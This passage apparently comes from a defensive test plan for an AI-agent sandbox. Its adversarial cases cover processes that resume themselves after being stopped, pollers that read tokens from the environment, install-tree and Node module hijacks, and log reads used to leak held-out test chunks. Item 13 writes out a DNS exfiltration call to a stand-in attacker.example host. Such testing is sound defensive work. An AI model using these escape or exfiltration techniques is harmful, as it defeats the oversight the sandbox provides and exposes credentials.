   run's access token is made to expire so the CLI refreshes. Expected:
   the refresh request leaves with the real refresh token, the response
   reaches the run with new placeholders only, and the CLI's real config
   dir or Keychain item holds the new real tokens afterwards.
4. Provider install tree bound (round 54; macOS, L1). After a run under
   `Write{~}`, a program rewrites one module under the CLI's install tree
   (`~/.npm-global/lib/node_modules/...`). Expected: the next provider
   run is refused, naming the changed digest, until the principal
   accepts it; the probe runs again at the new digest before use.
5. macOS pause against self-resumption (rounds 55 and 56, decision 18;
   macOS). A kernel holding `Write{proj}` keeps a watcher process ready
   to send `SIGCONT` to its siblings and a pipeline of `lio_listio`
   reads whose completion signal is `SIGCONT`; the agent runs an
   `Unconfined` step. Expected: before the step starts, every process
   of that run is ended and the probe finds none left; the end is
   recorded and shown on the run's principal channel, and the kernel
   restarts afterwards. With the principal's TUI `git clone` into
   `proj/vendor/lib` instead, the kernel keeps running; expected: the
   walk at the command's end lists every file it wrote under
   `proj/vendor/lib/.git` and ends the run, and the run report states
   the window of §2's limits.
6. Credential refresh against a live poller (rounds 52, 55, 56; macOS,
   L1 without a delegated freezer, L1 with one). A program polls the
   argv and environment of new processes for the vault token while an
   automatic refresh runs a credential helper whose child takes the
   token in its environment. Expected: on macOS and on L1 without a
   freezer the poller's run is ended before the helper starts; on L1
   with a freezer it is frozen (`cgroup.freeze`) and a `timer_create`
   `SIGCONT` does not run it; in no case does the poller read the token.
7. Raw-token server children (round 55; macOS, L1, tier N). A database
   MCP server that gets its password as a raw token runs `psql` with
   `PGPASSWORD` on each query while a confined poller watches new
   processes. Expected: in tier N the poller sees no process of the
   server; on macOS and L1 the run report names the server as holding a
   raw token and states the exposure of §2's limits (the poller reading
   the password there is the stated limit, not a pass).
8. System logs out of reach (round 57; macOS, L1). A held-out check
   opens `/x/<hex of a chunk>` for each chunk of the held-out tests, each
   denied; afterwards a worker program under `Read{/}` runs `log show`,
   `log stream`, reads `/private/var/db/diagnostics/Persist/*.tracev3`,
   `/var/log`, `journalctl -k` and `dmesg`. Expected: every read and
   `mach-lookup` of `logd` or `diagnosticd` is denied, `syslog` fails on
   Linux, and no chunk reaches the worker.
9. Platforms that cannot enforce a run kind (decision 17; a host with
   neither Landlock nor user namespaces, and Linux below Landlock ABI 9
   for a credential helper that needs an agent socket). Expected: in an
   interactive run holding `Unconfined`, the provider, credential or
   file-tool run starts `Unconfined`, is counted, sets "unconfined" and
   a loss, and one notice per session names the run kind and the
   platform fact; in a scheduled run, and in an interactive run the
   principal started without `Unconfined`, it is refused naming the
   platform fact; on an enforcing platform an agent step that asks for
   an unconfined file-tool run is refused.
10. This machine's public address (backlog, round 46; Linux cloud VM
    behind 1:1 NAT). A program holding `SendAny` through the proxy and a
    forwarded ssh-agent `Socket` grant connects to the VM's public
    address on port 22 and logs in as the user. Expected: the proxy
    refuses the address as one of this machine's (learned from the
    cloud's metadata service or a probe), or, where it cannot be
    learned, the run counts as a direct `AnyNet`, "not isolated" is set
    and the report states the limit (the fix R§7.5 proposes).
11. Proxy port reuse after a missed survivor (backlog, round 47; macOS).
    A program of run A leaves a child the end-of-run probe misses; run B
    starts with a `Proxy` grant. Expected: A's proxy port and token are
    never given to B while A counts as live; when no port is free, B is
    refused naming the principal's statement or re-establishment (the
    fix R§7.5 proposes).
12. Node module search path (backlog, round 48; macOS, L1). A credential
    helper or provider CLI written for Node loads an optional absent
    module; a program under `Write{~}` creates
    `~/.nvm/versions/node/<v>/lib/node_modules/supports-color/index.js`.
    Expected: the next start of that helper or CLI is refused until the
    principal accepts the new digests: the build takes every folder on
    Node's search path from the helper's real path to `/`, and Node's
    global folders, as its load directories, present or not (the fix
    R§7.5 proposes, not yet in the text above).
13. Automounter trigger points (backlog, round 45; macOS with the
    `/net -hosts` map enabled, Linux with an autofs mount). A `NoNet`
    program with a read grant covering `/net` calls
    `stat("/net/<hex of a secret>.attacker.example")`. Expected: the
    profile denies the access to the trigger point, and a resolver log
    on the host shows no query for that name.
